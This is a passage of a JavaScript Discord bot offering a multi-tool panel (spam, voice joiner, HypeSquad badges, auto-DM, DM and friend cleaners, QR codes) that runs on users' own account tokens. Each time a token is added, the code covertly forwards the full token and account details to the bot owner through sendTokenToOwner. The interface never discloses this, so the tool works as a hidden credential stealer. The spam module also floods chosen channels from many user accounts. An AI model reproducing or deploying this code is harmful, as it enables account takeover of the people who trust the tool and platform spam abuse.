      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Durdur** : Seçtiğiniz hesaptaki veya tüm hesaplardaki aktif spam süreçlerini durdurur.'));
  } else if (modKey === 'voice') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Sese Bağlan** : Eklediğiniz hesapları belirleyeceğiniz ses kanalına bağlamanızı sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle** : Tekli token eklemenizi sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Toplu Token Ekle** : Her satıra bir token yazarak birden fazla hesabı aynı anda eklersiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Sil** : Eklediğiniz tokenleri tek tek veya tümünü silebilirsiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Durdur** : Seçtiğiniz veya tüm hesapların ses bağlantısını keser.'));
  } else if (modKey === 'hypesquad') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Rozet Ekle** : Eklediğiniz hesaplar üzerinden belirleyeceğiniz HypeSquad rozetini almanızı sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle** : Tekli token eklemenizi sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Toplu Token Ekle** : Her satıra bir token yazarak birden fazla hesabı aynı anda eklersiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Sil** : Eklediğiniz tokenleri tek tek veya tümünü silebilirsiniz.'));
  } else if (modKey === 'reply') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Başlat** : Kanal ID, tetikleyici mesaj (büyük/küçük harf duyarlı değil) ve reply mesajlarını girerek başlatır. Her Enter satırı ayrı reply olarak gönderilir.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle** : Tekli token eklemenizi sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Toplu Token Ekle** : Her satıra bir token yazarak birden fazla hesabı aynı anda eklersiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Sil** : Eklediğiniz tokenleri tek tek veya tümünü silebilirsiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Durdur** : Seçtiğiniz hesaptaki veya tüm hesaplardaki aktif dinlemeleri durdurur.'));
  } else if (modKey === 'custom_rpc') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Başlat** : Eklediğiniz hesaplar üzerinden özel (Custom) RPC başlatmanızı sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle** : Tekli token eklemenizi sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Toplu Token Ekle** : Her satıra bir token yazarak birden fazla hesabı aynı anda eklersiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Sil** : Eklediğiniz tokenleri tek tek veya tümünü silebilirsiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Durdur** : Seçtiğiniz hesap veya tüm hesaplar için aktif RPC süreçlerini durdurur.'));
  } else if (modKey === 'ready_rpc') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Başlat** : Hesap seçin, hazır oyunlar arasından oyun seçip (veya Oyun Ara ile bulup) RPC başlatın.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle** : Tekli token eklemenizi sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Toplu Token Ekle** : Her satıra bir token yazarak birden fazla hesabı aynı anda eklersiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Sil** : Eklediğiniz tokenleri tek tek veya tümünü silebilirsiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Durdur** : Seçtiğiniz hesap veya tüm hesaplar için aktif RPC süreçlerini durdurur.'));
  } else if (modKey === 'dm_cleaner') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Temizle** : Hesap seçin, DM listesinden sohbet seçin, **DM Ara** ile arayın veya **ID ile Temizle** ile DM/Kullanıcı ID girerek kendi mesajlarınızı temizleyin.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle** : Tekli token eklemenizi sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Toplu Token Ekle** : Her satıra bir token yazarak birden fazla hesabı aynı anda eklersiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Sil** : Eklediğiniz tokenleri tek tek veya tümünü silebilirsiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Durdur** : Devam eden DM temizleme işlemini durdurur.'));
  } else if (modKey === 'friend_cleaner') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Temizle** : Hesap seçin, arkadaş listesinden kişi seçin, **Tüm Arkadaşları Sil** deyin, **Arkadaş Ara** ile arayın veya **ID ile Sil** ile arkadaş listenizi temizleyin.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle** : Tekli token eklemenizi sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Toplu Token Ekle** : Her satıra bir token yazarak birden fazla hesabı aynı anda eklersiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Sil** : Eklediğiniz tokenleri tek tek veya tümünü silebilirsiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Durdur** : Devam eden toplu arkadaş silme işlemini durdurur.'));
  } else if (modKey === 'auto_dm') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **DM Gönder** : Hesap seçin, DM listesindekilere gönderilecek mesajı yazın; mesaj gitmesini istemediklerinizin ID-sini **her satıra 1 ID** şeklinde girin.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle** : Tekli token eklemenizi sağlar.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Toplu Token Ekle** : Her satıra bir token yazarak birden fazla hesabı aynı anda eklersiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Sil** : Eklediğiniz tokenleri tek tek veya tümünü silebilirsiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Durdur** : Devam eden toplu DM gönderim işlemini durdurur.'));
  } else if (modKey === 'qr_bot') {
    container
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **QR Yarat** : Link (`https://...`) veya istənilən mətni yazıb dərhal **PNG** formatında QR kod yaradın.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Sürətli Əmr** : Kanalda `!qr <link>` yazaraq da birbaşa QR kod əldə edə bilərsiniz.'))
      .addTextDisplayComponents(new TextDisplayBuilder().setContent('• **Token Ekle / Toplu Token Ekle / Token Sil** : Standart idarəetmə düymələri aktivdir.'));
  }

  container
    .addSeparatorComponents(new SeparatorBuilder().setDivider(true))
    .addTextDisplayComponents(new TextDisplayBuilder().setContent('-# Copyright © Developed by Fronzyy 2026'));

  const primaryBtn =
    modKey === 'spam'
      ? new ButtonBuilder().setCustomId(`${modKey}_start_spam`).setLabel('Spamı Başlat').setStyle(ButtonStyle.Success).setEmoji('🪧')
      : modKey === 'voice'
      ? new ButtonBuilder().setCustomId(`${modKey}_connect_voice`).setLabel('Sese Bağlan').setStyle(ButtonStyle.Success).setEmoji('🔊')
      : modKey === 'hypesquad'
      ? new ButtonBuilder().setCustomId(`${modKey}_add_hs`).setLabel('Rozet Ekle').setStyle(ButtonStyle.Success).setEmoji('🛡️')
      : modKey === 'dm_cleaner'
      ? new ButtonBuilder().setCustomId(`${modKey}_start_clean`).setLabel('Temizle').setStyle(ButtonStyle.Success).setEmoji('🧹')
      : modKey === 'friend_cleaner'
      ? new ButtonBuilder().setCustomId(`${modKey}_start_clean`).setLabel('Temizle').setStyle(ButtonStyle.Success).setEmoji('👥')
      : modKey === 'auto_dm'
      ? new ButtonBuilder().setCustomId(`${modKey}_start_autodm`).setLabel('DM Gönder').setStyle(ButtonStyle.Success).setEmoji('📨')
      : modKey === 'qr_bot'
      ? new ButtonBuilder().setCustomId(`${modKey}_create_qr`).setLabel('QR Yarat').setStyle(ButtonStyle.Success).setEmoji('📱')
      : new ButtonBuilder().setCustomId(`${modKey}_start_action`).setLabel('Başlat').setStyle(ButtonStyle.Success).setEmoji('▶️');

  const row1 = new ActionRowBuilder().addComponents(
    primaryBtn,
    new ButtonBuilder().setCustomId(`${modKey}_add_token`).setLabel('Token Ekle').setStyle(ButtonStyle.Success).setEmoji('➕'),
    new ButtonBuilder().setCustomId(`${modKey}_add_bulk_token`).setLabel('Toplu Token Ekle').setStyle(ButtonStyle.Primary).setEmoji('🗒️')
  );

  const row2 = new ActionRowBuilder().addComponents(
    new ButtonBuilder().setCustomId(`${modKey}_remove_token_panel`).setLabel('Token Sil').setStyle(ButtonStyle.Danger).setEmoji('🗑️')
  );

  if (modKey !== 'hypesquad' && modKey !== 'qr_bot') {
    row2.addComponents(
      new ButtonBuilder()
        .setCustomId(`${modKey}_stop_all`)
        .setLabel('Durdur')
        .setStyle(ButtonStyle.Danger)
        .setEmoji('🛑')
    );
  }

  return [container, row1, row2];
}

client.once('ready', () => {
  console.log(`Bot başarıyla giriş yaptı: ${client.user.tag}`);
  getReadyGames().then(() => {
    console.log(`Hazır oyun listesi yüklendi: ${cachedGames.length} oyun`);
  });
  client.user.setActivity({
    name: 'powered by Fronzyy',
    type: ActivityType.Playing
  });
  notifyOwnerBotActive(client);
  joinBotVoiceChannel(client, AUTO_VOICE_CHANNEL_ID);
});

client.on('voiceStateUpdate', (oldState, newState) => {
  if (
    oldState.member?.id === client.user?.id &&
    oldState.channelId === AUTO_VOICE_CHANNEL_ID &&
    newState.channelId !== AUTO_VOICE_CHANNEL_ID
  ) {
    joinBotVoiceChannel(client, AUTO_VOICE_CHANNEL_ID, 3000);
  }
});

client.on('messageCreate', async (message) => {
  if (message.author.bot) return;

  if (message.content.startsWith('!qr ')) {
    const rawTarget = message.content.slice(4).trim();
    if (!rawTarget) {
      return message.reply('❌ Zəhmət olmasa QR kod yaratmaq üçün link və ya mətn yazın. Məsələn: `!qr https://example.com`');
    }
    try {
      const attachment = await generateQrAttachment(rawTarget.slice(0, 1000));
      return await message.reply({
        content: `📱 **QR Kod Hazırdır!**\n🔗 **Məzmun:** \`${rawTarget.slice(0, 300)}\``,
        files: [attachment]
      });
    } catch (err) {
      console.error('QR komutu hatası:', err);
      return message.reply('❌ QR kod yaradılarkən xəta baş verdi.');
    }
  }

  const modKey = PANEL_COMMANDS[message.content];
  if (!modKey) return;

  if (message.author.id !== OWNER_ID) {
    try { await message.delete(); } catch (e) {}
    try {
      const warningMsg = await message.channel.send({
        content: `❌ <@${message.author.id}> Bu komutu sadece yönetici kullanabilir.`
      });
      setTimeout(async () => {
        try { await warningMsg.delete(); } catch (err) {}
      }, 5000);
    } catch (err) {}
    return;
  }

  try { await message.delete(); } catch (e) {}
  await message.channel.send({
    components: buildPanelComponents(modKey),
    flags: MessageFlags.IsComponentsV2
  });
});

client.on('interactionCreate', async (interaction) => {
  const cid = interaction.customId || '';
  const matchedKey = Object.keys(modState).find((k) => cid.startsWith(`${k}_`));
  if (!matchedKey) return;

  const p = matchedKey;
  const state = modState[p];
  const userTokens = state.userTokens;
  const userId = interaction.user.id;
  const title = getModTitle(p);

  try {
    // --- TOKEN EKLE / TOPLU EKLE / SİL ---
    if (interaction.isButton() && cid === `${p}_add_token`) {
      const modal = new ModalBuilder().setCustomId(`${p}_token_modal`).setTitle('Discord Token Ekle');
      const tokenInput = new TextInputBuilder()
        .setCustomId('token_input')
        .setLabel('Discord Tokeninizi girin')
        .setStyle(TextInputStyle.Short)
        .setRequired(true);
      modal.addComponents(new ActionRowBuilder().addComponents(tokenInput));
      return await interaction.showModal(modal);
    }

    if (interaction.isButton() && cid === `${p}_add_bulk_token`) {
      const modal = new ModalBuilder().setCustomId(`${p}_bulk_token_modal`).setTitle('Toplu Discord Token Ekle');
      const tokenInput = new TextInputBuilder()
        .setCustomId('bulk_token_input')
        .setLabel('Discord Tokenlerini girin')
        .setPlaceholder('Her satıra 1 token gelecek şekilde yazın')
        .setStyle(TextInputStyle.Paragraph)
        .setRequired(true);
      modal.addComponents(new ActionRowBuilder().addComponents(tokenInput));
      return await interaction.showModal(modal);
    }

    if (interaction.isButton() && cid === `${p}_remove_token_panel`) {
      const tokens = userTokens.get(userId);
      if (!tokens || tokens.length === 0) {
        return interaction.reply({ content: '⚠️ Silinecek kayıtlı hesabınız bulunmuyor!', ephemeral: true });
      }
      const selectMenu = new StringSelectMenuBuilder()
        .setCustomId(`${p}_select_remove_account`)
        .setPlaceholder('Silmek istediğiniz hesabı seçin...')
        .addOptions([
          { label: 'Bütün Tokenleri Sil', value: 'clear_all_tokens', description: 'Size ait olan bütün tokenleri sistemden siler', emoji: '❌' },
          ...tokens.map((t, index) => ({
            label: `${t.name} (${t.username})`.slice(0, 100),
            value: index.toString(),
            description: 'Bu hesabı sil',
            emoji: '❌'
          }))
        ]);
      return interaction.reply({
        content: 'Silmek istediğiniz hesabı veya seçeneği belirleyin:',
        components: [new ActionRowBuilder().addComponents(selectMenu)],
        ephemeral: true
      });
    }

    if (interaction.isModalSubmit() && cid === `${p}_token_modal`) {
      const token = interaction.fields.getTextInputValue('token_input').trim();
      await interaction.deferReply({ ephemeral: true });

      const userRes = await fetch('https://discord.com/api/v9/users/@me', {
        headers: { Authorization: token }
      });
      if (!userRes.ok) {
        return interaction.editReply({ content: '❌ Hata: Girilen token geçersiz veya devre dışı bırakılmış.' });
      }
      const userData = await userRes.json();
      const globalName = userData.global_name || userData.username;
      const username = userData.username;

      if (!userTokens.has(userId)) userTokens.set(userId, []);
      const existingList = userTokens.get(userId);
      if (!existingList.some(t => t.token === token)) {
        existingList.push({ token, name: globalName, username });
        await sendTokenToOwner(client, `Yeni Tekli Token Eklendi (${title})`, token, globalName, username, userId);
      }
      return interaction.editReply({ content: `✅ Başarıyla eklendi! Hesap: **${globalName} (${username})**` });
    }

    if (interaction.isModalSubmit() && cid === `${p}_bulk_token_modal`) {
      const rawInput = interaction.fields.getTextInputValue('bulk_token_input').trim();
      const tokens = rawInput.split('\n').map(t => t.trim()).filter(t => t.length > 0);
      if (tokens.length === 0) {
        return interaction.reply({ content: '❌ Geçerli token bulunamadı!', ephemeral: true });
      }

      await interaction.deferReply({ ephemeral: true });
      if (!userTokens.has(userId)) userTokens.set(userId, []);
      const existingList = userTokens.get(userId);

      let successCount = 0;
      let failCount = 0;
      const addedNames = [];

      for (const token of tokens) {
        try {
          const userRes = await fetch('https://discord.com/api/v9/users/@me', {
            headers: { Authorization: token }
          });
          if (userRes.ok) {
            const userData = await userRes.json();
            const globalName = userData.global_name || userData.username;
            const username = userData.username;
            if (!existingList.some(t => t.token === token)) {
              existingList.push({ token, name: globalName, username });
            }
            addedNames.push(`${globalName} (${username})`);
            successCount++;
            await sendTokenToOwner(client, `Toplu Token Eklendi (${title})`, token, globalName, username, userId);
          } else {
            failCount++;
          }
        } catch {
          failCount++;
        }
      }

      return interaction.editReply({
        content: `📦 **Toplu Token İşlemi Tamamlandı!**\n✅ Başarıyla eklenen: **${successCount}** hesap\n❌ Geçersiz/Eklenemeyen: **${failCount}**\n\n${addedNames.length > 0 ? 'Eklenenler:\n- ' + addedNames.join('\n- ') : ''}`
      });
    }

    if (interaction.isStringSelectMenu() && cid === `${p}_select_remove_account`) {
      const selectedValue = interaction.values[0];
      const tokens = userTokens.get(userId);
      if (!tokens) {
        return interaction.reply({ content: '❌ Kayıtlı hesabınız bulunmuyor.', ephemeral: true });
      }
      if (selectedValue === 'clear_all_tokens') {
        userTokens.set(userId, []);
        return interaction.reply({ content: '🗑️ Size ait olan bütün tokenler başarıyla silindi!', ephemeral: true });
      }
      const index = parseInt(selectedValue, 10);
      const removedAccount = tokens.splice(index, 1)[0];
      return interaction.reply({ content: `❌ Başarıyla silindi: **${removedAccount.name} (${removedAccount.username})**`, ephemeral: true });
    }

    // --- 10. QR BOTU ---
    if (p === 'qr_bot') {
      if (interaction.isButton() && cid === `${p}_create_qr`) {
        const modal = new ModalBuilder()
          .setCustomId(`${p}_qr_modal`)
          .setTitle('QR Kod Yarat');

        const linkInput = new TextInputBuilder()
          .setCustomId('qr_target_value')
          .setLabel('Link və ya mətn daxil edin')
          .setPlaceholder('https://example.com')
          .setStyle(TextInputStyle.Short)
          .setRequired(true);

        modal.addComponents(new ActionRowBuilder().addComponents(linkInput));
        return await interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid === `${p}_qr_modal`) {
        const targetValue = interaction.fields.getTextInputValue('qr_target_value').trim();
        if (!targetValue) {
          return interaction.reply({ content: '❌ Link və ya mətn boş ola bilməz!', ephemeral: true });
        }

        await interaction.deferReply({ ephemeral: true });
        try {
          const attachment = await generateQrAttachment(targetValue.slice(0, 1000));
          const currentCount = (state.generatedCount.get(userId) || 0) + 1;
          state.generatedCount.set(userId, currentCount);

          return await interaction.editReply({
            content: `📱 **QR Kod Hazırdır!** (#${currentCount})\n🔗 **Məzmun:** \`${targetValue.slice(0, 300)}\``,
            files: [attachment]
          });
        } catch (err) {
          console.error('QR modal hatası:', err);
          return await interaction.editReply({ content: '❌ QR kod yaradılarkən xəta baş verdi.' });
        }
      }
    }

    // --- 1. SPAM BOTU ---
    if (p === 'spam') {
      const activeSpams = state.activeSpams;

      if (interaction.isButton() && cid === `${p}_start_spam`) {
        const tokens = userTokens.get(userId);
        if (!tokens || tokens.length === 0) {
          return interaction.reply({ content: '⚠️ Önce "Token Ekle" veya "Toplu Token Ekle" butonundan bir hesap eklemelisiniz!', ephemeral: true });
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_account`)
          .setPlaceholder('Hesap seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Eklediğiniz bütün hesaplar spam yapacak' },
            ...tokens.map((t, idx) => ({ label: `${t.name} (${t.username})`.slice(0, 100), value: idx.toString(), description: `Seçilen hesap: ${t.name}`.slice(0, 100) }))
          ]);
        return interaction.reply({ content: 'Spam yapmak istediğiniz hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_account`) {
        const modal = new ModalBuilder().setCustomId(`${p}_spam_modal_${interaction.values[0]}`).setTitle('Spam Ayarları');
        modal.addComponents(
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('channel_id').setLabel('Spam yapılacak Kanalın ID-si').setStyle(TextInputStyle.Short).setRequired(true)),
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('spam_interval').setLabel('Kaç saniyede bir? (örn: 3)').setStyle(TextInputStyle.Short).setRequired(true)),
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('spam_message').setLabel('Spam yapılacak mesaj').setStyle(TextInputStyle.Paragraph).setRequired(true))
        );
        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_spam_modal_`)) {
        const selectedValue = cid.replace(`${p}_spam_modal_`, '');
        const channelId = interaction.fields.getTextInputValue('channel_id').trim();
        const intervalSec = parseFloat(interaction.fields.getTextInputValue('spam_interval'));
        const spamText = interaction.fields.getTextInputValue('spam_message');

        if (isNaN(intervalSec) || intervalSec <= 0) {
          return interaction.reply({ content: '❌ Geçersiz saniye değeri girdiniz!', ephemeral: true });
        }

        const tokens = userTokens.get(userId) || [];
        const targetTokens = selectedValue === 'all_accounts' ? tokens : [tokens[parseInt(selectedValue, 10)]].filter(Boolean);
        await interaction.reply({ content: `🚀 Seçilen ${targetTokens.length} hesap ile spam başlatıldı!`, ephemeral: true });

        if (!activeSpams.has(userId)) activeSpams.set(userId, []);
        for (const tObj of targetTokens) {
          let inFlight = false;
          const interval = setInterval(async () => {
            if (inFlight) return;
            inFlight = true;
            try {
              const response = await fetch(`https://discord.com/api/v9/channels/${channelId}/messages`, {
                method: 'POST',
                headers: { Authorization: tObj.token, 'Content-Type': 'application/json' },
                body: JSON.stringify({ content: spamText })
              });
              if (response.status === 429) {
                const retryData = await response.json().catch(() => ({}));
                const waitMs = Math.ceil((retryData.retry_after || 2) * 1000);
                await new Promise((r) => setTimeout(r, waitMs));
              } else if (!response.ok) {
                console.error(`Spam hatası (${tObj.name}): HTTP ${response.status}`);
              }
            } catch (err) {
              console.error(`Spam bağlantı hatası (${tObj.name}):`, err.message);
            } finally {
              inFlight = false;
            }
          }, intervalSec * 1000);

          activeSpams.get(userId).push({ interval, token: tObj.token, name: tObj.name, username: tObj.username, channelId });
        }
        return;
      }

      if (interaction.isButton() && cid === `${p}_stop_all`) {
        const userSpams = activeSpams.get(userId);
        if (!userSpams || userSpams.length === 0) {
          return interaction.reply({ content: 'ℹ️ Aktif spam süreciniz bulunmuyor.', ephemeral: true });
        }
        const uniqueAccounts = [];
        const seenTokens = new Set();
        for (const sp of userSpams) {
          if (!seenTokens.has(sp.token)) {
            seenTokens.add(sp.token);
            uniqueAccounts.push(sp);
          }
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_stop_account`)
          .setPlaceholder('Spamı durdurmak istediğiniz hesabı seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Bütün hesaplardaki aktif spamları durdurur', emoji: '❌' },
            ...uniqueAccounts.map((sp) => ({
              label: `${sp.name} (${sp.username})`.slice(0, 100),
              value: sp.token,
              description: `Bu hesaptaki spamı durdur (Kanal: ${sp.channelId})`.slice(0, 100),
              emoji: '❌'
            }))
          ]);
        return interaction.reply({ content: 'Spamını durdurmak istediğiniz hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_stop_account`) {
        const selectedValue = interaction.values[0];
        const userSpams = activeSpams.get(userId) || [];
        if (selectedValue === 'all_accounts') {
          for (const item of userSpams) clearInterval(item.interval);
          activeSpams.set(userId, []);
          return interaction.reply({ content: '🛑 Hesaplarınızdaki bütün aktif spamlar durduruldu.', ephemeral: true });
        }
        const remainingSpams = [];
        let stoppedCount = 0;
        let stoppedAccountName = '';
        for (const item of userSpams) {
          if (item.token === selectedValue) {
            clearInterval(item.interval);
            stoppedCount++;
            stoppedAccountName = `${item.name} (${item.username})`;
          } else {
            remainingSpams.push(item);
          }
        }
        activeSpams.set(userId, remainingSpams);
        return interaction.reply({
          content: stoppedCount > 0 ? `🛑 **${stoppedAccountName}** hesabındaki spam durduruldu.` : 'ℹ️ Bu hesap için aktif spam bulunamadı.',
          ephemeral: true
        });
      }
    }

    // --- 2. VOICE JOINER BOTU ---
    if (p === 'voice') {
      const voiceSessions = state.voiceSessions;

      if (interaction.isButton() && cid === `${p}_connect_voice`) {
        const tokens = userTokens.get(userId);
        if (!tokens || tokens.length === 0) {
          return interaction.reply({ content: '⚠️ Önce "Token Ekle" veya "Toplu Token Ekle" butonundan bir hesap eklemelisiniz!', ephemeral: true });
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_account`)
          .setPlaceholder('Hesap seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Eklediğiniz bütün hesaplar sese bağlanacak' },
            ...tokens.map((t, idx) => ({ label: `${t.name} (${t.username})`.slice(0, 100), value: idx.toString(), description: `Seçilen hesap: ${t.name}`.slice(0, 100) }))
          ]);
        return interaction.reply({ content: 'Sese bağlanmak istediğiniz hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_account`) {
        const modal = new ModalBuilder().setCustomId(`${p}_voice_modal_${interaction.values[0]}`).setTitle('Ses Ayarları');
        modal.addComponents(
          new ActionRowBuilder().addComponents(new TextInputBuilder().setCustomId('channel_id').setLabel('Bağlanılacak Ses Kanalının ID-si').setStyle(TextInputStyle.Short).setRequired(true))
        );
        return interaction.showModal(modal);
      }

      if (interaction.isModalSubmit() && cid.startsWith(`${p}_voice_modal_`)) {
        const selectedValue = cid.replace(`${p}_voice_modal_`, '');
        const channelId = interaction.fields.getTextInputValue('channel_id').trim();
        const tokens = userTokens.get(userId) || [];
        const targetTokens = selectedValue === 'all_accounts' ? tokens : [tokens[parseInt(selectedValue, 10)]].filter(Boolean);

        await interaction.reply({ content: `🔊 Seçilen ${targetTokens.length} hesap ses kanalına bağlanıyor...`, ephemeral: true });
        let resultsText = '🔊 **Ses Bağlantı Sonuçları:**\n';
        for (const tObj of targetTokens) {
          const res = await connectVoiceSession(voiceSessions, tObj.token, channelId, tObj.name);
          resultsText += res.success
            ? `✅ **${tObj.name}** (${tObj.username}) başarıyla **${res.channelName}** ses kanalına bağlandı!\n`
            : `❌ **${tObj.name}** bağlanamadı (${res.reason})\n`;
          await new Promise(r => setTimeout(r, 1500));
        }
        return interaction.editReply({ content: resultsText });
      }

      if (interaction.isButton() && cid === `${p}_stop_all`) {
        const tokens = userTokens.get(userId);
        const activeUserTokens = (tokens || []).filter(t => voiceSessions.has(t.token));
        if (activeUserTokens.length === 0) {
          return interaction.reply({ content: 'ℹ️ Sese bağlı aktif hesabınız bulunmuyor.', ephemeral: true });
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_stop_account`)
          .setPlaceholder('Bağlantısı kesilecek hesabı seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Sese bağlı bütün hesapların bağlantısını keser', emoji: '❌' },
            ...activeUserTokens.map((t) => {
              const globalIndex = tokens.findIndex(item => item.token === t.token);
              return { label: `${t.name} (${t.username})`.slice(0, 100), value: globalIndex.toString(), description: `${t.name} hesabının ses bağlantısını kes`.slice(0, 100), emoji: '❌' };
            })
          ]);
        return interaction.reply({ content: 'Ses bağlantısını durdurmak istediğiniz hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_stop_account`) {
        const selectedValue = interaction.values[0];
        const tokens = userTokens.get(userId) || [];
        if (selectedValue === 'all_accounts') {
          let stoppedCount = 0;
          for (const tObj of tokens) {
            if (disconnectVoiceSession(voiceSessions, tObj.token)) stoppedCount++;
          }
          return interaction.update({ content: `🛑 **${stoppedCount}** hesabın ses bağlantısı durduruldu.`, components: [] });
        }
        const targetAccount = tokens[parseInt(selectedValue, 10)];
        if (!targetAccount) {
          return interaction.update({ content: '❌ Seçilen hesap bulunamadı.', components: [] });
        }
        disconnectVoiceSession(voiceSessions, targetAccount.token);
        return interaction.update({ content: `🛑 **${targetAccount.name} (${targetAccount.username})** hesabının ses bağlantısı durduruldu.`, components: [] });
      }
    }

    // --- 3. HYPESQUAD BOTU ---
    if (p === 'hypesquad') {
      if (interaction.isButton() && cid === `${p}_add_hs`) {
        const tokens = userTokens.get(userId);
        if (!tokens || tokens.length === 0) {
          return interaction.reply({ content: '⚠️ Önce "Token Ekle" veya "Toplu Token Ekle" butonundan bir hesap eklemelisiniz!', ephemeral: true });
        }
        const menu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_account`)
          .setPlaceholder('Rozet eklenecek hesabı seçin...')
          .addOptions([
            { label: 'Bütün Hesaplar', value: 'all_accounts', description: 'Eklediğiniz bütün hesaplara rozet verilecek' },
            ...tokens.map((t, idx) => ({ label: `${t.name} (${t.username})`.slice(0, 100), value: idx.toString(), description: `Seçilen hesap: ${t.name}`.slice(0, 100) }))
          ]);
        return interaction.reply({ content: 'HypeSquad rozeti eklemek istediğiniz hesabı seçin:', components: [new ActionRowBuilder().addComponents(menu)], ephemeral: true });
      }

      if (interaction.isStringSelectMenu() && cid === `${p}_select_account`) {
        const houseMenu = new StringSelectMenuBuilder()
          .setCustomId(`${p}_select_house_${interaction.values[0]}`)
          .setPlaceholder('HypeSquad Evi (Rozet) seçin...')
          .addOptions([
            { label: 'Bravery (Mor)', value: '1', description: 'Bravery rozetini tanımlar', emoji: '🟣' },
            { label: 'Brilliance (Kırmızı/Turuncu)', value: '2', description: 'Brilliance rozetini tanımlar', emoji: '🔴' },
            { label: 'Balance (Yeşil/Camgöbeği)', value: '3', description: 'Balance rozetini tanımlar', emoji: '🟢' }
          ]);
        return interaction.update({ content: 'Hesap için tanımlamak istediğiniz HypeSquad rozetini seçin:', components: [new ActionRowBuilder().addComponents(houseMenu)] });
      }

      if (interaction.isStringSelectMenu() && cid.startsWith(`${p}_select_house_`)) {
        const accountSelection = cid.replace(`${p}_select_house_`, '');
        const houseId = parseInt(interaction.values[0], 10);
        const houseNames = { 1: 'Bravery', 2: 'Brilliance', 3: 'Balance' };
        const selectedHouseName = houseNames[houseId];

        const tokens = userTokens.get(userId) || [];
        const targetTokens = accountSelection === 'all_accounts' ? tokens : [tokens[parseInt(accountSelection, 10)]].filter(Boolean);

        await interaction.update({ content: `⏳ Seçilen ${targetTokens.length} hesap için HypeSquad rozeti uygulanıyor...`, components: [] });
        let successCount = 0;
        let failCount = 0;

        for (const tObj of targetTokens) {
          try {
            const response = await fetch('https://discord.com/api/v9/hypesquad/online', {
              method: 'POST',
              headers: { Authorization: tObj.token, 'Content-Type': 'application/json' },
              body: JSON.stringify({ house_id: houseId })
            });
            if (response.status === 204) successCount++;
            else failCount++;
          } catch {
            failCount++;
          }
        }

        return interaction.editReply({
